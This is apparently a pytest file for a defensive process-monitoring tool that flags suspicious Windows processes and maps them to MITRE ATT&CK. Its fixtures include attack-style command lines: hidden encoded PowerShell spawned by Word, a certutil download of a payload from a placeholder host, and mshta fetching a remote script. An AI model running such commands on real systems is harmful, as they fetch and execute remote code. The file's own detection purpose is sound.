"""Tests for contextual process detection, MITRE mapping, and live monitor safety."""

from __future__ import annotations

from unittest.mock import patch

from agent.live_process_monitor import monitor_processes
from agent.mitre_mapper import map_behavior_to_mitre
from agent.process_scanner import evaluate_process_context, scan_suspicious_processes
from analyzer.process_analyzer import analyze_processes


def test_06_normal_windows_utilities_do_not_trigger_high_alerts() -> None:
    """TEST 6: Legitimate Windows utilities without suspicious indicators are Info/safe."""
    benign_procs = [
        {
            "pid": 1001,
            "ppid": 500,
            "name": "cmd.exe",
            "exe_path": r"C:\Windows\System32\cmd.exe",
            "cmdline": r"C:\Windows\System32\cmd.exe /c dir",
            "parent_name": "explorer.exe",
        },
        {
            "pid": 1002,
            "ppid": 500,
            "name": "powershell.exe",
            "exe_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "cmdline": "powershell.exe -NoLogo",
            "parent_name": "WindowsTerminal.exe",
        },
        {
            "pid": 1003,
            "ppid": 1001,
            "name": "whoami.exe",
            "exe_path": r"C:\Windows\System32\whoami.exe",
            "cmdline": "whoami",
            "parent_name": "cmd.exe",
        },
    ]

    result = analyze_processes(process_records=benign_procs)
    assert result["total_scanned"] == 3
    assert result["suspicious_processes"] == []
    assert result["mitre_matches"] == []
    assert result["alerts"] == []


def test_07_suspicious_command_line_indicators_trigger_contextual_alerts() -> None:
    """TEST 7: Encoded PowerShell, LOLBin download, and Office->shell trigger alerts."""
    suspicious_procs = [
        {
            "pid": 2001,
            "ppid": 1500,
            "name": "powershell.exe",
            "exe_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "cmdline": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA",
            "parent_name": "winword.exe",
        },
        {
            "pid": 2002,
            "ppid": 1501,
            "name": "certutil.exe",
            "exe_path": r"C:\Windows\System32\certutil.exe",
            "cmdline": "certutil.exe -urlcache -split -f http://example.invalid/payload.bin",
            "parent_name": "cmd.exe",
        },
    ]

    result = analyze_processes(process_records=suspicious_procs)
    assert len(result["suspicious_processes"]) == 2
    assert len(result["alerts"]) == 2
    severities = {a["severity"] for a in result["alerts"]}
    assert severities.issubset({"High", "Critical"})
    assert any(a["mitre_id"] == "T1059.001" for a in result["alerts"])
    assert any(a["mitre_id"] == "T1105" for a in result["alerts"])


def test_08_mitre_mapping_requires_behavioral_evidence() -> None:
    """TEST 8: MITRE mapping returns None without indicators and maps with evidence."""
    assert map_behavior_to_mitre("cmd.exe", [], "cmd.exe") is None
    assert map_behavior_to_mitre("powershell.exe", [], "powershell.exe") is None

    ps_map = map_behavior_to_mitre(
        "powershell.exe",
        ["Encoded/obfuscated PowerShell indicator(s): -enc"],
        "powershell.exe -enc AAAA",
    )
    assert ps_map is not None
    assert ps_map["technique_id"] == "T1059.001"
    assert "attack.mitre.org" in ps_map["url"]

    mshta_map = map_behavior_to_mitre(
        "mshta.exe",
        ["LOLBin mshta.exe invoked with remote or inline script target"],
        "mshta.exe http://example.invalid/test.hta",
    )
    assert mshta_map is not None
    assert mshta_map["technique_id"] == "T1218.005"


def test_analyze_processes_calls_scanner_once() -> None:
    """Verify the historical double-scan bug in analyze_processes() is resolved."""
    with patch(
        "analyzer.process_analyzer.scan_suspicious_processes",
        wraps=scan_suspicious_processes,
    ) as spy:
        analyze_processes(process_records=[])
        assert spy.call_count == 1


def test_none_exe_path_and_secret_redaction_safe() -> None:
    """Ensure None exe_path does not crash and CLI secrets are redacted."""
    proc = evaluate_process_context(
        {
            "pid": 3001,
            "name": "python.exe",
            "exe_path": None,
            "cmdline": "python.exe sync.py --password=SuperSecretValue123",
        }
    )
    assert proc["is_suspicious"] is False
    assert "SuperSecretValue123" not in proc["cmdline"]
    assert "[REDACTED]" in proc["cmdline"]

    # Ensure live_process_monitor single iteration completes without AttributeError
    with patch("agent.live_process_monitor.scan_suspicious_processes") as mock_scan:
        mock_scan.return_value = {"suspicious_processes": []}
        monitor_processes(interval=0, iterations=1)
        mock_scan.assert_called_once()


def test_low_severity_path_only_observation_does_not_spam_alerts() -> None:
    """Path-only non-interpreter binaries are flagged Low in process view without High alerts."""
    result = analyze_processes(
        process_records=[
            {
                "pid": 4001,
                "ppid": 500,
                "name": "updater.exe",
                "exe_path": r"C:\Users\Lab\AppData\Roaming\Vendor\updater.exe",
                "cmdline": "updater.exe --check",
                "parent_name": "explorer.exe",
            }
        ]
    )
    assert len(result["suspicious_processes"]) == 1
    assert result["suspicious_processes"][0]["severity"] == "Low"
    assert result["alerts"] == []
